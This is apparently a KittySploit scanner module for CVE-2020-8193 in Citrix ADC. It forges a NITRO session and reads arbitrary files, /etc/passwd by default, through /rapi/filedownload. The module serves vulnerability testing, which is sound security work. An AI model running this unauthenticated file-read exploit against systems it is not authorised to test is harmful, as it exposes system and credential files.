#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2020-8193 — Citrix ADC unauthenticated session + /rapi/filedownload file read."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.citrix_adc import Citrix_adc

DEFAULT_PROBE = "/etc/passwd"


class Module(Scanner, Citrix_adc):
    __info__ = {
        "name": "Citrix ADC CVE-2020-8193 file read detect",
        "description": (
            "Detects CVE-2020-8193 on Citrix ADC / NetScaler management UI: forged "
            "NITRO login establishes a session, then /rapi/filedownload returns "
            "arbitrary paths (jas502n / CTX276688 chain)."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": ["CVE-2020-8193"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2020-8193",
            "https://support.citrix.com/article/CTX276688",
            "https://github.com/jas502n/CVE-2020-8193",
            "https://dmaasland.github.io/posts/citrix.html",
        ],
        "tags": [
            "web",
            "scanner",
            "citrix",
            "adc",
            "netscaler",
            "lfi",
            "unauth",
            "cve-2020-8193",
        ],
        "agent": {
            "risk": "active",
            "effects": ["network_probe", "active_exploitation"],
            "expected_requests": 5,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
            "chain": {
                "suggested_followups": [
                    "auxiliary/admin/http/citrix_adc_cve_2020_8193_file_read",
                    "scanner/http/netscaler_gateway_detect",
                    "scanner/http/cve_2020_8194_detect",
                ],
            },
        },
    }

    probe_file = OptString(DEFAULT_PROBE, "Absolute path to verify read", False, advanced=True)

    def run(self):
        rand = self.citrix_bootstrap_file_download()
        if not rand:
            return False

        target = str(self.probe_file or DEFAULT_PROBE).strip() or DEFAULT_PROBE
        r = self.citrix_file_download(rand, target)
        if not self.citrix_is_file_download(r):
            return False

        body = r.content or b""
        if not self.citrix_body_looks_like_passwd(body):
            text = body.decode("utf-8", errors="replace")
            if len(text.strip()) < 8:
                return False

        self.set_info(
            severity="high",
            cve="CVE-2020-8193",
            reason="Citrix ADC /rapi/filedownload unauthenticated read",
            probe_file=target,
            path=self.citrix_join_path(self.citrix_base_path(), "/rapi/filedownload"),
            confidence="high",
        )
        return True